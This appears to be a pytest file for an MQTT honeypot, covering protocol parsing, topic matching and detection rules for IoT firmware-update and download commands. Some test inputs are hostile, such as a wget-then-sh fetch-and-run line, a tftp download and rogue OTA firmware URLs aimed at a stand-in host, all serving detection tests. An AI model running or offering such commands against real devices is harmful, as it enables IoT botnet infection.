import struct

import pytest
from pydantic import ValidationError

from honeypot.deception.iot.mqtt.codec import (
    MQTTError,
    Reader,
    UnsupportedProtocolError,
    connack,
    matches,
    parse_connect,
    parse_publish,
    parse_subscribe,
    shared_filter,
    valid_topic_filter,
    valid_topic_name,
    varint,
)
from honeypot.deception.iot.mqtt.plugin import payload_text
from honeypot.deception.iot.mqtt.rules import (
    device_firmware,
    firmware_update,
    message_findings,
    subscription_enumeration,
)
from honeypot.deception.iot.mqtt.settings import MQTTSettings, RetainedMessage


def text(value: str) -> bytes:
    raw = value.encode()
    return struct.pack(">H", len(raw)) + raw


@pytest.mark.parametrize(
    ("value", "encoded"),
    [
        (0, b"\x00"),
        (127, b"\x7f"),
        (128, b"\x80\x01"),
        (16_383, b"\xff\x7f"),
        (16_384, b"\x80\x80\x01"),
        (268_435_455, b"\xff\xff\xff\x7f"),
    ],
)
def test_variable_byte_integers(value: int, encoded: bytes) -> None:
    assert varint(value) == encoded
    assert Reader(encoded).varint() == value


def test_variable_byte_integers_are_at_most_four_bytes() -> None:
    with pytest.raises(MQTTError):
        Reader(b"\xff\xff\xff\xff\x01").varint()


@pytest.mark.parametrize("raw", [b"\x00\x02\xc3", b"\x00\x02\xff\xfe", b"\x00\x01\x00"])
def test_bad_strings_are_refused(raw: bytes) -> None:
    with pytest.raises(MQTTError):
        Reader(raw).string()


def test_properties() -> None:
    raw = b"\x01\x01" + b"\x26" + text("k") + text("v") + b"\x0b\x80\x01" + b"\x26" + text("k")
    raw += text("w")
    values = Reader(varint(len(raw)) + raw).properties()
    assert values == {0x01: [1], 0x26: [("k", "v"), ("k", "w")], 0x0B: [128]}
    with pytest.raises(MQTTError):
        Reader(b"\x02\x7f\x00").properties()
    with pytest.raises(MQTTError):
        Reader(b"\x05\x02\x00\x00").properties()
    with pytest.raises(MQTTError):
        Reader(varint(130) + b"\x01\x00" * 65).properties()


def connect_body(level: int = 4, flags: int = 0x02, payload: bytes = text("id")) -> bytes:
    name = "MQIsdp" if level == 3 else "MQTT"
    body = text(name) + bytes([level, flags]) + b"\x00\x3c"
    if level == 5:
        body += b"\x00"
    return body + payload


def test_connect_with_everything() -> None:
    payload = text("dev-1") + text("will/topic") + text("bye") + text("user") + text("pw")
    connect = parse_connect(connect_body(flags=0xEE, payload=payload))
    assert connect.version == "3.1.1"
    assert (connect.client_id, connect.username, connect.password) == ("dev-1", "user", b"pw")
    assert connect.will is not None
    assert (connect.will.topic, connect.will.payload, connect.will.qos) == ("will/topic", b"bye", 1)
    assert connect.will.retain
    assert connect.clean
    assert connect.keep_alive == 60


def test_connect_versions() -> None:
    assert parse_connect(connect_body(level=3)).version == "3.1"
    connect = parse_connect(connect_body(level=5))
    assert connect.version == "5.0"
    assert connect.authentication_method is None
    with pytest.raises(UnsupportedProtocolError):
        parse_connect(text("MQTT") + b"\x03\x02\x00\x3c" + text("id"))
    with pytest.raises(UnsupportedProtocolError):
        parse_connect(text("HTTP") + b"\x04\x02\x00\x3c" + text("id"))


@pytest.mark.parametrize(
    "body",
    [
        connect_body(flags=0x03),
        connect_body(flags=0x1C, payload=text("id") + text("t") + text("m")),
        connect_body(flags=0x20),
        connect_body(payload=text("id") + b"x"),
        connect_body(flags=0x82),
        b"",
    ],
)
def test_bad_connects(body: bytes) -> None:
    with pytest.raises(MQTTError):
        parse_connect(body)


def test_publish() -> None:
    message = parse_publish(0x0B, text("a/b") + b"\x00\x05" + b"payload", 4)
    assert (message.topic, message.qos, message.retain, message.packet_id) == ("a/b", 1, True, 5)
    assert message.payload == b"payload"
    message = parse_publish(0x00, text("a") + b"\x02\x01\x01" + b"x", 5)
    assert (message.properties, message.payload) == ({0x01: [1]}, b"x")
    with pytest.raises(MQTTError):
        parse_publish(0x06, text("a"), 4)
    with pytest.raises(MQTTError):
        parse_publish(0x02, text("a") + b"\x00\x00", 4)


def test_subscribe_options() -> None:
    packet_id, items = parse_subscribe(b"\x00\x09\x00" + text("a/#") + b"\x2e", 5)
    assert packet_id == 9
    (item,) = items
    assert (item.qos, item.no_local, item.retain_as_published, item.retain_handling) == (
        2,
        True,
        True,
        2,
    )
    with pytest.raises(MQTTError):
        parse_subscribe(b"\x00\x09" + text("a") + b"\x04", 4)
    with pytest.raises(MQTTError):
        parse_subscribe(b"\x00\x09\x00" + text("a") + b"\x30", 5)
    with pytest.raises(MQTTError):
        parse_subscribe(b"\x00\x09", 4)


def test_connack_formats() -> None:
    assert connack(4, 0) == b"\x20\x02\x00\x00"
    assert connack(5, 0x86) == b"\x20\x03\x00\x86\x00"


@pytest.mark.parametrize(
    ("topic_filter", "valid"),
    [
        ("#", True),
        ("+", True),
        ("a/+/c", True),
        ("a/#", True),
        ("+/+/#", True),
        ("", False),
        ("a/#/c", False),
        ("a#", False),
        ("a/b+", False),
        ("/", True),
    ],
)
def test_topic_filters(topic_filter: str, valid: bool) -> None:
    assert valid_topic_filter(topic_filter) is valid


def test_topic_names() -> None:
    assert valid_topic_name("a/b")
    assert not valid_topic_name("")
    assert not valid_topic_name("a/+")
    assert not valid_topic_name("a/#")


@pytest.mark.parametrize(
    ("topic_filter", "topic", "expected"),
    [
        ("#", "a/b", True),
        ("a/#", "a", True),
        ("a/#", "a/b/c", True),
        ("a/+", "a/b", True),
        ("a/+", "a/b/c", False),
        ("a/+", "a", False),
        ("+/+", "/b", True),
        ("a/b", "a/b", True),
        ("a/b", "a/c", False),
        ("#", "$SYS/broker/version", False),
        ("+/broker/version", "$SYS/broker/version", False),
        ("$SYS/#", "$SYS/broker/version", True),
    ],
)
def test_matching(topic_filter: str, topic: str, expected: bool) -> None:
    assert matches(topic_filter, topic) is expected


def test_shared_subscriptions() -> None:
    assert shared_filter("a/b") is None
    assert shared_filter("$share/group/a/#") == "a/#"
    assert shared_filter("$share/group") == ""
    assert shared_filter("$share/+/a") == ""


def test_payload_text() -> None:
    assert payload_text(b"on") == "on"
    assert payload_text(b"\xff\x00") == "<2 bytes: ff00>"
    long = payload_text(b"x" * 2000)
    assert long.endswith(" ... (2000 bytes)")
    assert long.startswith("x" * 1024 + " ")


@pytest.mark.parametrize(
    ("topic", "firmware"),
    [
        ("cmnd/tasmota_1/POWER", "Tasmota"),
        ("cmnd/tasmotas/Backlog", "Tasmota"),
        ("cmnd/a/b/c", None),
        ("shellies/shelly1-1/relay/0/command", "Shelly"),
        ("shellies/command", "Shelly"),
        ("zigbee2mqtt/lock/set", "Zigbee2MQTT"),
        ("zigbee2mqtt/bridge/request/permit_join", "Zigbee2MQTT"),
        ("zigbee2mqtt/lock", None),
        ("homeassistant/switch/node/plug/config", "Home Assistant"),
        ("homeassistant/light/lamp/config", "Home Assistant"),
        ("home/livingroom/temperature", None),
    ],
)
def test_device_command_topics(topic: str, firmware: str | None) -> None:
    assert device_firmware(topic) == firmware


@pytest.mark.parametrize(
    ("topic", "payload", "expected"),
    [
        ("cmnd/t/OtaUrl", "http://203.0.113.9/fw.bin", True),
        ("cmnd/t/upgrade", "1", True),
        ("cmnd/t/Backlog", "OtaUrl http://x/fw.bin; Upgrade 1", True),
        ("cmnd/t/Backlog", "Power on", False),
        ("shellies/s1/command", "update_fw", True),
        ("zigbee2mqtt/bridge/request/device/ota_update/update", "{}", True),
        ("cmnd/t/Power", "upgrade", False),
    ],
)
def test_firmware_updates(topic: str, payload: str, expected: bool) -> None:
    assert firmware_update(topic, payload) is expected


def test_download_commands() -> None:
    (finding,) = message_findings("bots/x", "cd /tmp; wget http://203.0.113.9/x.sh; sh x.sh")
    assert finding.rule_id == "mqtt-download-command"
    assert message_findings("bots/x", "tftp -g -r x 203.0.113.9")[0].rule_id == (
        "mqtt-download-command"
    )
    assert message_findings("bots/x", "use curl to fetch it later") == []
    assert message_findings("home/door", "closed") == []


def test_subscription_enumeration() -> None:
    for topic_filter in ("#", "+/#", "+/+/#"):
        found = subscription_enumeration(topic_filter)
        assert found is not None
        assert found.rule_id == "mqtt-subscribe-all"
    sys_topics = subscription_enumeration("$SYS/broker/#")
    assert sys_topics is not None
    assert sys_topics.rule_id == "mqtt-sys-topics"
    assert subscription_enumeration("home/#") is None
    assert subscription_enumeration("+") is None


def test_settings() -> None:
    settings = MQTTSettings()
    assert settings.allow_anonymous
    assert len(settings.retained) == 9
    for topic in ("a/+", "a/#", "$SYS/x", ""):
        with pytest.raises(ValidationError):
            RetainedMessage(topic=topic, payload="x")
    with pytest.raises(ValidationError):
        MQTTSettings(broker_version="bad\nversion")
    assert MQTTSettings(broker_version=None).broker_version is None
